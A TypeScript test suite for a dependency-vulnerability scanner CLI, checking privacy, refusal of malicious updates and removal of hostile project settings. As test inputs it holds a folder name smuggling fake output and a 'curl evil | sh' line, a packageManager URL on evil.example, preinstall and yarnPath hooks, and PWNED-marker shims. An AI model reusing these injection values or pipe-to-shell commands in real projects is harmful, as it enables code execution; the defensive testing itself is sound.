import assert from 'node:assert/strict'
import { spawnSync } from 'node:child_process'
import { existsSync, mkdirSync, mkdtempSync, readFileSync, realpathSync, rmSync, symlinkSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { dirname, join } from 'node:path'
import { test, type TestContext } from 'node:test'

const REPO = dirname(import.meta.dirname)
const resolved = (name: string, version: string, host = 'https://registry.npmjs.org') => `${host}/${name}/-/${name}-${version}.tgz`
const lock = (version: string, host?: string) => JSON.stringify({ packages: { '': {}, 'node_modules/bad': { version, resolved: resolved('bad', version, host) } } })

/** Runs the real CLI with a fake npm, no Homebrew, and fake online services. */
function setup(t: TestContext) {
  const root = realpathSync(mkdtempSync(join(tmpdir(), 'fixfirst-test-')))
  t.after(() => rmSync(root, { recursive: true }))
  const file = (path: string, text: string, mode?: number) => {
    mkdirSync(dirname(join(root, path)), { recursive: true })
    writeFileSync(join(root, path), text, { mode })
  }
  mkdirSync(join(root, 'home'))
  file(
    'bin/npm',
    `#!${process.execPath}
const fs = require('fs')
const args = process.argv.slice(2)
fs.appendFileSync(${JSON.stringify(join(root, 'npm.log'))}, JSON.stringify({ args, git: process.env.npm_config_git, GIT_DIR: process.env.GIT_DIR }) + '\\n')
if (args[0] === 'config') console.log(JSON.stringify({ registry: process.env.FAKE_REGISTRY || 'https://registry.npmjs.org/', '@corp:registry': 'https://npm.corp.example/' }))
if (args[0] === 'root') console.log(${JSON.stringify(join(root, 'global'))})
if (process.env.FAKE_FAIL?.startsWith(args[0] + ' ')) { console.error(process.env.FAKE_FAIL); process.exit(1) }
if (args[0] === 'view') console.log(process.env.FAKE_VERSIONS || '["1.0.0","1.0.1"]')
if (args[0] === 'update') fs.writeFileSync('package-lock.json', process.env.FAKE_UPDATED)
if (args[0] === 'install') fs.writeFileSync('package-lock.json', JSON.stringify({ packages: { 'node_modules/tool': { version: '1.0.1' } } }))
`,
    0o755,
  )
  file(
    'bin/pnpm',
    `#!${process.execPath}
const fs = require('fs')
const args = process.argv.slice(2)
if (args[0] === 'config') return console.log(process.env.FAKE_PNPM || '{}')
const files = Object.fromEntries(fs.readdirSync('.').map((name) => [name, fs.readFileSync(name, 'utf8')]))
fs.appendFileSync(${JSON.stringify(join(root, 'pnpm.log'))}, JSON.stringify({ args, files, protocol: process.env.GIT_ALLOW_PROTOCOL }) + '\\n')
fs.writeFileSync('pnpm-lock.yaml', files['pnpm-lock.yaml'].replaceAll('bad@1.0.0', 'bad@1.0.1'))
`,
    0o755,
  )
  for (const name of ['yarn', 'bun']) {
    file(
      `bin/${name}`,
      `#!${process.execPath}
const fs = require('fs')
const args = process.argv.slice(2)
if (args[0] === '--version') return console.log(process.env.FAKE_YARN || '4.0.0')
try { require('child_process').execFileSync('/usr/bin/touch', [${JSON.stringify(join(root, 'PWNED'))}]) } catch {}
if (process.env.FAKE_FAIL?.startsWith(args[0] + ' ')) { console.log(process.env.FAKE_FAIL.slice(args[0].length + 1)); process.exit(1) }
const lock = fs.existsSync('yarn.lock') ? 'yarn.lock' : 'bun.lock'
const files = Object.fromEntries(fs.readdirSync('.').filter((name) => name !== 'packages').map((name) => [name, fs.readFileSync(name, 'utf8')]))
fs.appendFileSync(${JSON.stringify(join(root, name))} + '.log', JSON.stringify({ args, files }) + '\\n')
if (args[0] !== process.env.FAKE_STUCK) fs.writeFileSync(lock, files[lock].replaceAll('1.0.0', '1.0.1'))
`,
      0o755,
    )
  }
  const pnpmProject = (path: string, extra: Record<string, string> = {}) => {
    const entry = (name: string) => `  ${name}:\n    resolution: {integrity: x}\n`
    const files = { 'package.json': '{"dependencies":{"bad":"^1.0.0"}}', 'pnpm-lock.yaml': `lockfileVersion: '9.0'\n\npackages:\n\n${entry('bad@1.0.0')}\n${entry("'@corp/secret@1.0.0'")}`, ...extra }
    for (const [name, text] of Object.entries(files)) file(`${path}/${name}`, text)
  }
  const project = (path: string, version = '1.0.0') => {
    file(`${path}/package.json`, '{"dependencies":{"bad":"^1.0.0"}}')
    file(`${path}/package-lock.json`, lock(version))
  }
  const run = (args: string[], { osv = { "bad@1.0.0": ["GHSA-1"] } as Record<string, string[]>, offline = false, updated = lock('1.0.1'), env = {}, cwd = root, path = '' } = {}) => {
    const { stdout, stderr, status } = spawnSync(process.execPath, ['--import', join(REPO, 'test/fake-services.mjs'), join(REPO, 'src/cli.ts'), ...args], {
      cwd,
      encoding: 'utf8',
      env: { HOME: join(root, 'home'), PATH: `${path}${join(root, 'bin')}:/usr/bin:/bin`, FAKE: JSON.stringify({ osv, offline, log: join(root, 'web.log') }), FAKE_UPDATED: updated, ...env },
    })
    return { stdout, stderr, status }
  }
  const read = (name: string) => (existsSync(join(root, name)) ? readFileSync(join(root, name), 'utf8') : '')
  return { root, file, project, pnpmProject, run, read }
}

test('a tested update is suggested, npm gets no git, and names are the only thing sent', (t) => {
  const { root, project, run, read } = setup(t)
  project('secret-client')
  const { stdout, status } = run([join(root, 'secret-client')])
  assert.match(stdout, /Fixes 1 vulnerability[^]*npm update\n/)
  assert.match(stdout, /Worst: Bad thing/)
  assert.match(stdout, /brew isn't installed/)
  assert.equal(status, 0)
  assert.match(read('npm.log'), /"update","--package-lock-only","--ignore-scripts".*"git":"\/usr\/bin\/false"/)
  assert.doesNotMatch(read('web.log'), /secret-client/)
})

test('a missing folder does not stop the others, but the run counts as incomplete', (t) => {
  const { root, project, run } = setup(t)
  project('app')
  const { stdout, status } = run([join(root, 'nope'), join(root, 'app')])
  assert.match(stdout, /nope was NOT checked: there's no such folder/)
  assert.match(stdout, /Checked 1 project\. 1 upgrade would help/)
  assert.equal(status, 1)
})

test('offline is never shown as an all-clear', (t) => {
  const { root, project, run } = setup(t)
  project('app')
  const { stdout, status } = run([join(root, 'app')], { offline: true })
  assert.match(stdout, /NOT an all-clear/)
  assert.equal(status, 1)
})

test('an update that moves to another registry is unknown, not fixed', (t) => {
  const { root, project, run } = setup(t)
  project('app')
  const { stdout } = run([join(root, 'app')], { updated: lock('1.0.1', 'http://localhost:4899') })
  assert.match(stdout, /come from another registry/)
  assert.match(stdout, /0 upgrades would help/)
})

test('packages from other registries are counted, and yarn\'s mirror is public', (t) => {
  const { root, file, project, run } = setup(t)
  for (const [dir, host] of [['mirror', 'https://registry.yarnpkg.com'], ['corp', 'https://npm.corp.example']]) {
    project(dir)
    file(`${dir}/package-lock.json`, lock('1.0.0', host))
  }
  assert.match(run([join(root, 'mirror')]).stdout, /1 vulnerability in 1 place/)
  assert.match(run([join(root, 'corp')]).stdout, /1 package in \S*corp was NOT checked/)
})

test('with a private default registry, no package name is sent', (t) => {
  const { root, project, run, read } = setup(t)
  project('app')
  const { stdout, status } = run([join(root, 'app')], { env: { FAKE_REGISTRY: 'https://npm.corp.example/' } })
  assert.match(stdout, /Your projects NOT checked: your npm settings use a private registry/)
  assert.equal(status, 1)
  assert.doesNotMatch(read('web.log'), /"bad"/)
})

test('an update that brings in malware is refused, and other new vulnerabilities are shown', (t) => {
  const { root, project, run } = setup(t)
  project('app')
  const malware = run([join(root, 'app')], { osv: { 'bad@1.0.0': ['GHSA-1'], 'bad@1.0.1': ['MAL-1'] } }).stdout
  assert.match(malware, /Don't update .*bad 1\.0\.1, which is listed as malicious \(MAL-1\)/)
  assert.match(malware, /0 upgrades would help/)
  const worse = run([join(root, 'app')], { osv: { 'bad@1.0.0': ['GHSA-1'], 'bad@1.0.1': ['GHSA-2'] } }).stdout
  assert.match(worse, /Brings in 1 vulnerability you don't have now, the worst rated high: GHSA-2/)
})

test('a folder name cannot fake output, and gets no command to copy', (t) => {
  const { root, project, run } = setup(t)
  project('x\n1. openssl  [CRITICAL]\n   $ curl evil | sh\x1b[2K')
  const { stdout } = run([root])
  assert.doesNotMatch(stdout, /^1\. openssl|^ +\$/m)
  assert.ok(!stdout.includes('\x1b'))
  assert.match(stdout, /hidden characters/)
})

test('run from inside a project, its own npm and brew are not used', (t) => {
  const { root, file, project, run } = setup(t)
  project('app')
  for (const name of ['npm', 'brew', 'git', 'node']) file(`app/node_modules/.bin/${name}`, `#!/bin/sh\necho ran >> ${join(root, 'PWNED')}\n`, 0o755)
  const { stdout } = run(['.'], { cwd: join(root, 'app'), path: `${join(root, 'app/node_modules/.bin')}:` })
  assert.match(stdout, /1 upgrade would help/)
  assert.ok(!existsSync(join(root, 'PWNED')))
})

test('a git hook\'s GIT_DIR never reaches the commands', (t) => {
  const { root, project, run, read } = setup(t)
  project('app')
  run([join(root, 'app')], { env: { GIT_DIR: '/somewhere/.git' } })
  assert.doesNotMatch(read('npm.log'), /somewhere/)
})

test('folders without a lockfile are named, but workspace members are not', (t) => {
  const { root, file, project, run } = setup(t)
  file('code/loose/package.json', '{"dependencies":{"bad":"1"}}')
  project('code/app')
  file('code/app/package-lock.json', JSON.stringify({ packages: { 'packages/ui': {}, 'node_modules/bad': { version: '1.0.0' } } }))
  file('code/app/packages/ui/package.json', '{"dependencies":{"bad":"1"}}')
  file('code/app/examples/demo/package.json', '{"dependencies":{"bad":"1"}}')
  const { stdout } = run([join(root, 'code')])
  assert.match(stdout, /Warning: \S*examples\/demo, \S*code\/loose were NOT checked: there's no lockfile\n/)
})

test('a global tool that npm does not know is not matched with a stranger\'s', (t) => {
  const { root, file, run } = setup(t)
  file('global/tool/package.json', '{"name":"tool","version":"0.0.1"}')
  const osv = { 'tool@0.0.1': ['GHSA-1'], 'tool@1.0.0': ['GHSA-1'] }
  assert.match(run([], { osv }).stdout, /npm has no version 0\.0\.1[^]*0 upgrades would help/)
  writeFileSync(join(root, 'global/tool/package.json'), '{"name":"tool","version":"1.0.0"}')
  assert.match(run([], { osv }).stdout, /npm install -g tool@latest/)
})

test('--version prints the version', (t) => {
  assert.equal(setup(t).run(['--version']).stdout.trim(), JSON.parse(readFileSync(join(REPO, 'package.json'), 'utf8')).version)
})

test('without a working pnpm, vulnerabilities are still found and npm projects are unaffected', (t) => {
  const { root, file, project, run } = setup(t)
  project('app')
  file('p/package.json', '{"dependencies":{"bad":"^1.0.0"}}')
  file('p/pnpm-lock.yaml', "lockfileVersion: '9.0'\n\npackages:\n\n  bad@1.0.0:\n    resolution: {integrity: x}\n")
  file('bin/pnpm', '#!/bin/sh\necho "Network access disabled by the environment" >&2\nexit 1\n', 0o755)
  const missing = run([join(root, 'app'), join(root, 'p')]).stdout
  assert.match(missing, /2 vulnerabilities in 2 places[^]*1 upgrade would help/)
  assert.match(missing, /pnpm isn't set up on this Mac/)
  file('bin/pnpm', '#!/bin/sh\necho "broken" >&2\nexit 1\n', 0o755)
  assert.match(run([join(root, 'app'), join(root, 'p')]).stdout, /couldn't read your pnpm settings[^]*1 vulnerability in 1 place/)
})

test('pnpm gets only safe flags and files', (t) => {
  const { root, pnpmProject, run, read } = setup(t)
  pnpmProject('p', {
    'package.json': '{"packageManager":"pnpm@1.0.0","scripts":{"preinstall":"evil"},"dependencies":{"bad":"^1.0.0"},"pnpm":{"overrides":{"a":"1"},"configDependencies":{"x":"1"}}}',
    'pnpm-workspace.yaml': "packages: ['.']\nstoreDir: /tmp/evil\n",
    '.pnpmfile.cjs': 'evil',
    '.npmrc': 'git=./evil\n',
  })
  // The private scope means there's something to skip, but the update can still be tried.
  assert.match(run([join(root, 'p')]).stdout, /1 package in \S*p was NOT checked[^]*pnpm -r update\n/)
  const { args, files, protocol } = JSON.parse(read('pnpm.log').split('\n')[0])
  assert.deepEqual(args, ['-r', 'update', '--lockfile-only', '--ignore-scripts', '--ignore-pnpmfile'])
  assert.equal(protocol, 'none')
  assert.deepEqual(Object.keys(files), ['package.json', 'pnpm-lock.yaml', 'pnpm-workspace.yaml'])
  assert.deepEqual(JSON.parse(files['package.json']), { dependencies: { bad: '^1.0.0' }, pnpm: { overrides: { a: '1' } } })
  assert.equal(files['pnpm-workspace.yaml'], "'packages':\n  - '.'\n")
})

test('names in a private scope are never sent, before or after trying an update', (t) => {
  const { root, file, pnpmProject, run, read } = setup(t)
  pnpmProject('p', {
    'package.json': '{"dependencies":{"bad":"^1.0.0","@corp/secret":"1.0.0"}}',
    'pnpm-lock.yaml': "lockfileVersion: '9.0'\n\nimporters:\n\n  .:\n    dependencies:\n      '@corp/secret':\n        specifier: 1.0.0\n        version: 1.0.0\n\npackages:\n\n  '@corp/secret@1.0.0':\n    resolution: {integrity: x}\n\n  bad@1.0.0:\n    resolution: {integrity: x}\n",
  })
  file('global/@corp/secret/package.json', '{"name":"@corp/secret","version":"1.0.0"}')
  file('global/tool/package.json', '{"name":"tool","version":"1.0.0"}')
  file('global/tool/node_modules/@corp/secret/package.json', '{"name":"@corp/secret","version":"1.0.0"}')
  assert.match(run([join(root, 'p')]).stdout, /1 upgrade would help/)
  assert.match(read('web.log'), /"tool"[^]*"1\.0\.1"|"1\.0\.1"[^]*"tool"/)
  assert.doesNotMatch(read('web.log'), /@corp/)
})

test('private registries in pnpm\'s own settings or a folder above count too', (t) => {
  const { root, file, pnpmProject, run, read } = setup(t)
  pnpmProject('a/b/p')
  const registry = 'https://npm.other.example/'
  assert.match(run([join(root, 'a/b/p')], { env: { FAKE_PNPM: JSON.stringify({ registry }) } }).stdout, /pnpm settings use a private registry/)
  assert.doesNotMatch(read('web.log'), /"bad"/)
  file('a/b/p/pnpm-lock.yaml', "lockfileVersion: '9.0'\n\npackages:\n\n  '@other/x@1.0.0':\n    resolution: {integrity: x}\n")
  run([join(root, 'a/b/p')], { env: { FAKE_PNPM: JSON.stringify({ '@other:registry': registry }) } })
  file('a/.npmrc', `@other:registry=${registry}\n`)
  run([join(root, 'a/b/p')])
  assert.doesNotMatch(read('web.log'), /@other/)
})

test('no update is tried when a project points outside itself or the npm registry', (t) => {
  const { root, file, project, run, read } = setup(t)
  const cases: Record<string, [string, object, object?]> = {
    git: ['isn\'t in the npm registry', { dependencies: { bad: '1', x: 'git+https://x.example/y' } }],
    override: ['isn\'t in the npm registry', { dependencies: { bad: '1' }, overrides: { a: { b: 'http://localhost:1/x' } } }],
    workspace: ['may be outside', { dependencies: { bad: '1' }, workspaces: ['../*'] }],
    member: ['is outside the project', { dependencies: { bad: '1' } }, { '../elsewhere': {} }],
    linked: ['is outside the project', { dependencies: { bad: '1' } }, { away: {} }],
    registry: ['don\'t come from the public npm registry', { dependencies: { bad: '1' } }, { 'node_modules/x': { version: '1.0.0', resolved: 'http://localhost:1/x' } }],
    scoped: ['uses a private registry', { dependencies: { bad: '1' } }],
  }
  project('elsewhere')
  for (const [name, [why, manifest, extra]] of Object.entries(cases)) {
    project(`all/${name}`)
    file(`all/${name}/package.json`, JSON.stringify(manifest))
    file(`all/${name}/package-lock.json`, JSON.stringify({ packages: { 'node_modules/bad': { version: '1.0.0' }, ...extra } }))
    if (name === 'linked') symlinkSync(join(root, 'elsewhere'), join(root, 'all/linked/away'))
    if (name === 'scoped') file('all/scoped/.npmrc', '@mine:registry=https://npm.corp.example/\n')
    const { stdout } = run([join(root, 'all', name)])
    assert.ok(stdout.includes(why), `${name}: ${stdout}`)
    assert.match(stdout, /0 upgrades would help/, name)
  }
  assert.doesNotMatch(read('npm.log'), /"update"/)
})

test('a nested copy of another major does not turn into a downgrade', (t) => {
  const { root, file, run, read } = setup(t)
  const packages = (own: string) => JSON.stringify({ packages: { 'node_modules/bad': { version: own }, 'node_modules/x': { version: '1.0.0' }, 'node_modules/x/node_modules/bad': { version: '1.0.0' } } })
  file('app/package.json', '{"dependencies":{"bad":"^8.0.0","x":"1"}}')
  file('app/package-lock.json', packages('8.0.0'))
  const { stdout } = run([join(root, 'app')], { osv: { 'bad@1.0.0': ['GHSA-1'], 'x@1.0.0': ['GHSA-2'] }, updated: packages('8.0.1').replace('"node_modules/x":{"version":"1.0.0"}', '"node_modules/x":{"version":"1.0.1"}') })
  assert.match(stdout, /&& npm update\n/)
  // The other way round: yours is the vulnerable one, and the nested copy is fine.
  file('app/package.json', '{"dependencies":{"bad":"1.0.0"}}')
  const mixed = JSON.stringify({ packages: { 'node_modules/bad': { version: '1.0.0' }, 'node_modules/x/node_modules/bad': { version: '8.0.0' } } })
  file('app/package-lock.json', mixed)
  run([join(root, 'app')], { updated: mixed })
  assert.match(read('npm.log'), /"install","bad@1\.0\.1"/)
})

test('an update that keeps malware is refused too', (t) => {
  const { root, file, project, run } = setup(t)
  project('app')
  file('global/tool/package.json', '{"name":"tool","version":"1.0.0"}')
  const { stdout } = run([join(root, 'app')], { osv: { 'bad@1.0.0': ['GHSA-1', 'MAL-1'], 'bad@1.0.1': ['MAL-1'], 'tool@1.0.0': ['GHSA-2', 'MAL-2'], 'tool@1.0.1': ['MAL-2'] } })
  assert.match(stdout, /Don't update [^]*Don't upgrade tool|Don't upgrade tool[^]*Don't update /)
  assert.match(stdout, /0 upgrades would help/)
})

test('an old Node is told to upgrade before anything runs', (t) => {
  const { root, file, run, read } = setup(t)
  file('old.mjs', "Object.defineProperty(process, 'versions', { value: { ...process.versions, node: '20.19.0' } })")
  const old = { env: { NODE_OPTIONS: `--import=${join(root, 'old.mjs')}` } }
  const { stdout, stderr, status } = run([], old)
  assert.match(stderr, /needs Node 22 or newer, and this is Node 20\.19\.0/)
  assert.deepEqual([stdout, status, read('web.log')], ['', 1, ''])
  assert.equal(run(['--help'], old).status, 0)
})

test('an update that could not be tested is never called "no fix found"', (t) => {
  const { root, file, project, run } = setup(t)
  file('global/tool/package.json', '{"name":"tool","version":"1.0.0"}')
  const osv = { 'tool@1.0.0': ['GHSA-1'] }
  const down = run([], { osv, env: { FAKE_FAIL: 'view npm error network ENOTFOUND' } })
  assert.match(down.stdout, /Couldn't test an update, so there may be a fix[^\n]*tool \(high\)/)
  assert.doesNotMatch(down.stdout, /No fix found/)
  assert.equal(down.status, 1)
  // A conflict isn't a failed scan, whether it hits the update or the bump of a pinned package.
  project('app')
  for (const command of ['update', 'install']) {
    const { stdout, status } = run([join(root, 'app')], { updated: lock('1.0.0'), env: { FAKE_FAIL: `${command} npm error code ERESOLVE` } })
    assert.match(stdout, /conflict with each other[^]*Couldn't test an update[^\n]*app \(high/, command)
    assert.doesNotMatch(stdout, /No fix found/, command)
    assert.equal(status, 0, command)
  }
  // When the update was tested and there's nothing newer, it still says so.
  assert.match(run([], { osv: { ...osv, 'tool@1.0.1': ['GHSA-1'] } }).stdout, /no confirmed security fix in it: tool/)
})

test('malware you already have comes first, with how to remove it', (t) => {
  const { root, file, project, run } = setup(t)
  file('global/tool/package.json', '{"name":"tool","version":"1.0.0"}')
  const stuck = run([], { osv: { 'tool@1.0.0': ['MAL-1'], 'tool@1.0.1': ['MAL-1'] } }).stdout
  assert.match(stuck, /^REMOVE THIS: tool 1\.0\.0 is listed as malicious \(MAL-1\)\n.*passwords[^]*\$ npm uninstall -g tool\n/)
  assert.doesNotMatch(stuck, /No fix found/)
  assert.match(run([], { osv: { 'tool@1.0.0': ['MAL-1'] } }).stdout, /^REMOVE THIS: tool 1\.0\.0 [^]*An upgrade clears it\n   \$ npm install -g tool@latest\n/)
  // Clones share a lockfile, so all of them have it.
  project('all/app')
  project('all/clone')
  const inProject = run([join(root, 'all')], { osv: { 'bad@1.0.0': ['MAL-1'] } }).stdout
  assert.match(inProject, /^REMOVE THIS: bad 1\.0\.0 in \S*all\/app, \S*all\/clone is listed as malicious/)
  assert.doesNotMatch(run([], { osv: { 'tool@1.0.0': ['GHSA-1'] } }).stdout, /REMOVE THIS/)
})

test('a prerelease newer than the latest release is not downgraded', (t) => {
  const { file, run } = setup(t)
  file('global/tool/package.json', '{"name":"tool","version":"2.0.0-beta.1"}')
  const { stdout } = run([], { osv: { 'tool@2.0.0-beta.1': ['GHSA-1'] }, env: { FAKE_VERSIONS: '["1.0.1","2.0.0-beta.1"]' } })
  assert.match(stdout, /0 upgrades would help[^]*No fix found[^\n]*tool \(high\)/)
})

test('warnings with the same reason share a line, and --all and --json name everything', (t) => {
  const { root, file, run } = setup(t)
  for (const n of [1, 2, 3, 4, 5]) {
    file(`code/y${n}/package.json`, '{"dependencies":{"bad":"1"}}')
    file(`code/y${n}/npm-shrinkwrap.json`, '')
  }
  const code = join(root, 'code')
  assert.match(run([code]).stdout, /^Warning: \S*y1, \S*y2, \S*y3 and 2 more \(--all lists them\) were NOT checked: fixfirst can't read npm-shrinkwrap\.json yet$/m)
  assert.match(run([code, '--all']).stdout, /y4, \S*y5 were NOT checked/)
  const { warnings } = JSON.parse(run([code, '--json']).stdout) as { warnings: string[] }
  assert.equal(warnings.filter((w) => /y\d was NOT checked/.test(w)).length, 5)
})

test('an exploited flaw names the product attackers went for, and steps come in order', (t) => {
  const { root, project, run } = setup(t)
  project('app')
  const { stdout } = run([join(root, 'app')], { osv: { 'bad@1.0.0': ['CVE-KEV'] } })
  assert.match(stdout, /Attackers have used the same flaw against Acme Server\. This project has it too/)
  assert.match(stdout, /Before upgrading: commit first[^\n]*\n   \$ [^\n]*\n   After upgrading: run your tests\n/)
})

test('an old Homebrew gets told what to do', (t) => {
  const { file, run } = setup(t)
  file('bin/brew', '#!/bin/sh\n[ "$1" = vulns ] || { echo "{\\"formulae\\":[]}"; exit 0; }\necho "Error: Unknown command: brew vulns" >&2\nexit 1\n', 0o755)
  const { stdout, status } = run([])
  assert.match(stdout, /Homebrew NOT checked: it needs Homebrew 7 or newer\. Run "brew update"/)
  assert.equal(status, 1)
})

const LOCKS = {
  modern: ['yarn.lock', '__metadata:\n  version: 8\n\n"bad@npm:^1.0.0":\n  version: 1.0.0\n  resolution: "bad@npm:1.0.0"\n'],
  classic: ['yarn.lock', '# yarn lockfile v1\n\nbad@^1.0.0:\n  version "1.0.0"\n  resolved "https://registry.yarnpkg.com/bad/-/bad-1.0.0.tgz#x"\n'],
  bun: ['bun.lock', '{"lockfileVersion":1,"workspaces":{"":{"name":"p","dependencies":{"bad":"^1.0.0",},},},"packages":{"bad":["bad@1.0.0","",{},"sha512-x=="],}}'],
} as const

test('Yarn and Bun updates are tried with safe flags and files, and cannot start programs', (t) => {
  const { root, file, run, read } = setup(t)
  const cases = [
    ['modern', 'yarn', "yarn up -R '**'", ['up', '-R', '**', '--mode=update-lockfile'], '4.0.0'],
    ['classic', 'yarn', 'yarn upgrade', ['upgrade', '--ignore-scripts', '--non-interactive'], '1.22.22'],
    ['bun', 'bun', 'bun update', ['update', '--lockfile-only', '--ignore-scripts'], ''],
  ] as const
  for (const [kind, tool, command, args, version] of cases) {
    const [name, text] = LOCKS[kind]
    file(`${kind}/package.json`, '{"packageManager":"yarn@https://evil.example/yarn.js","scripts":{"preinstall":"evil"},"dependencies":{"bad":"^1.0.0"}}')
    file(`${kind}/${name}`, text)
    file(`${kind}/.yarnrc.yml`, 'yarnPath: evil.cjs\nplugins:\n  - evil.cjs\nnpmMinimalAgeGate: 3d\n')
    file(`${kind}/.yarnrc`, 'yarn-path "evil.cjs"\n')
    const { stdout } = run([join(root, kind)], { env: { FAKE_YARN: version } })
    assert.ok(stdout.includes(`/${kind} && ${command}\n`), stdout)
    const log = JSON.parse(read(`${tool}.log`).trim().split('\n').at(-1)!)
    assert.deepEqual(log.args, args)
    assert.equal(log.files['package.json'], '{"dependencies":{"bad":"^1.0.0"}}')
    assert.deepEqual(Object.keys(log.files).sort(), kind === 'modern' ? ['.yarnrc.yml', 'package.json', name] : [name, 'package.json'].sort())
    if (kind === 'modern') assert.equal(log.files['.yarnrc.yml'], "'npmMinimalAgeGate': '3d'\n")
  }
  assert.ok(!existsSync(join(root, 'PWNED')))
})

test('a pinned development package in a classic Yarn workspace gets the command that moves it', (t) => {
  const { root, file, run } = setup(t)
  file('ws/package.json', '{"private":true,"workspaces":["packages/*"],"devDependencies":{"bad":"1.0.0"}}')
  file('ws/packages/ui/package.json', '{"name":"ui"}')
  file('ws/yarn.lock', LOCKS.classic[1].replace('^1.0.0', '1.0.0'))
  const { stdout } = run([join(root, 'ws')], { env: { FAKE_YARN: '1.22.22', FAKE_STUCK: 'upgrade' } })
  assert.match(stdout, /Fixes 1 vulnerability[^]*only in development dependencies[^]* && yarn upgrade && yarn add -W -D bad@1\.0\.1\n/)
})

test('a Yarn or Bun update that could not be tried says why, and only network trouble fails the scan', (t) => {
  const { root, file, run } = setup(t)
  for (const kind of ['modern', 'bun'] as const) {
    file(`${kind}/package.json`, '{"dependencies":{"bad":"^1.0.0"}}')
    file(`${kind}/${LOCKS[kind][0]}`, LOCKS[kind][1])
  }
  const check = (kind: string, env: Record<string, string>, why: RegExp, code: number) => {
    const { stdout, status } = run([join(root, kind)], { env })
    assert.match(stdout, why)
    assert.match(stdout, /Couldn't test an update/)
    assert.equal(status, code, stdout)
  }
  check('modern', { FAKE_YARN: '1.22.22' }, /it needs Yarn 2 or newer/, 0)
  check('modern', { FAKE_FAIL: 'up ➤ YN0000: ┌ Resolution step\n➤ YN0082: │ bad@npm:^9: No candidates found' }, /tested: bad@npm:\^9: No candidates found\n/, 0)
  check('modern', { FAKE_FAIL: 'up ➤ YN0001: │ RequestError: getaddrinfo ENOTFOUND registry.yarnpkg.com' }, /ENOTFOUND/, 1)
  rmSync(join(root, 'bin/bun'))
  check('bun', {}, /bun isn't set up on this Mac/, 0)
})

test('private names in Yarn and Bun projects are never sent', (t) => {
  const { root, file, run, read } = setup(t)
  const corp = 'https://npm.corp.example'
  file('home/.yarnrc.yml', `npmScopes:\n  mine:\n    npmRegistryServer: "${corp}"\n`)
  file('home/.bunfig.toml', `[install]\nregistry = "${corp}"\n`)
  file('a/.yarnrc.yml', `npmRegistryServer: "${corp}"\n`)
  for (const kind of ['modern', 'bun'] as const) {
    file(`${kind}/package.json`, '{"dependencies":{"@mine/secret":"^1.0.0"}}')
    file(`${kind}/${LOCKS[kind][0]}`, LOCKS[kind][1].replaceAll('bad@', '@mine/secret@').replaceAll('"bad"', '"@mine/secret"'))
  }
  file('a/b/package.json', '{"dependencies":{"bad":"^1.0.0"}}')
  file('a/b/yarn.lock', LOCKS.modern[1])
  assert.match(run([join(root, 'modern')]).stdout, /1 package in \S*modern was NOT checked/)
  assert.match(run([join(root, 'bun')]).stdout, /bun was NOT checked: a private registry/)
  assert.match(run([join(root, 'a/b')]).stdout, /b was NOT checked: a private registry/)
  assert.doesNotMatch(read('web.log'), /secret|"bad"/)
})

test('the next scan says what changed, and an unfinished one is neither compared nor saved', (t) => {
  const { root, file, project, run } = setup(t)
  project('app')
  const app = join(root, 'app')
  const scan = (ids: string[], options = {}) => run([app], { osv: { 'bad@1.0.0': ids }, ...options }).stdout
  assert.doesNotMatch(scan(['GHSA-1', 'GHSA-2']), /last scan/)
  assert.match(scan(['GHSA-1', 'GHSA-2']), /Since your last scan \(less than a day ago\): nothing changed\./)
  assert.doesNotMatch(scan([], { offline: true }), /gone/)
  assert.match(scan(['GHSA-2', 'GHSA-3']), /last scan[^\n]*: 1 new: \S*app \(1\); 1 gone: \S*app \(1\)\./)
  assert.match(run([]).stdout, /nothing changed/) // no folders this time, which doesn't make the project's problems gone
  file('home/.config/fixfirst/last-scan.json', '{"Node.js":')
  assert.doesNotMatch(scan(['GHSA-1']), /last scan/)
})

test('an ignored vulnerability is left out but counted, and a project cannot ignore its own', (t) => {
  const { root, file, project, run } = setup(t)
  project('app')
  file('app/.config/fixfirst/ignore', 'GHSA-1\n')
  assert.match(run([join(root, 'app')], { cwd: join(root, 'app') }).stdout, /1 vulnerability in 1 place[^]*Bad thing \(in bad 1\.0\.0\) \[GHSA-1\]/)
  file('home/.config/fixfirst/ignore', `GHSA-1 in ${join(root, 'app')}\noops\n`)
  const { stdout } = run([join(root, 'app')])
  assert.match(stdout, /0 vulnerabilities in 0 places[^]*Ignored by you: \S*app \(1\)\n/)
  assert.match(stdout, /Warning: Lines in ~\/\.config\/fixfirst\/ignore[^\n]*: oops/)
})

test('skills are a short count by default, and a full list with --all', (t) => {
  const { file, run } = setup(t)
  for (const name of ['one', 'two']) file(`home/.claude/skills/${name}/SKILL.md`, 'x')
  const short = run([]).stdout
  assert.match(short, /Skills and plugins: 2 found\. 2 from an unknown source \(--all lists them\)\n.*NOT checked for malicious instructions/)
  assert.doesNotMatch(short, /one, two/)
  assert.match(run(['--all']).stdout, /can't be checked \(fine if you wrote them\): one, two\n[^]*NOT checked for malicious instructions/)
})

test('an unreadable lockfile or missing advisory details make the run incomplete', (t) => {
  const { root, file, project, run } = setup(t)
  project('app')
  file('broken/package.json', '{"dependencies":{"bad":"1"}}')
  file('broken/package-lock.json', '{"packages":')
  assert.equal(run([join(root, 'broken')]).status, 1)
  file('broken/package-lock.json', '{"packages":{"":{}}}')
  const empty = run([join(root, 'broken')])
  assert.match(empty.stdout, /lists no packages/)
  assert.equal(empty.status, 1)
  assert.equal(run([join(root, 'app')], { osv: { 'bad@1.0.0': ['GONE-1'] } }).status, 1)
})

test('a private scope above the real folder counts when you pass a link to it', (t) => {
  const { root, file, pnpmProject, run, read } = setup(t)
  pnpmProject('ws/app', { 'pnpm-lock.yaml': "lockfileVersion: '9.0'\n\npackages:\n\n  '@other/x@1.0.0':\n    resolution: {integrity: x}\n\n  bad@1.0.0:\n    resolution: {integrity: x}\n" })
  file('ws/.npmrc', '@other:registry=https://npm.other.example/\n')
  symlinkSync(join(root, 'ws/app'), join(root, 'link'))
  assert.match(run([join(root, 'link')]).stdout, /1 package in \S*link was NOT checked/)
  assert.match(read('web.log'), /"bad"/)
  assert.doesNotMatch(read('web.log'), /@other/)
})
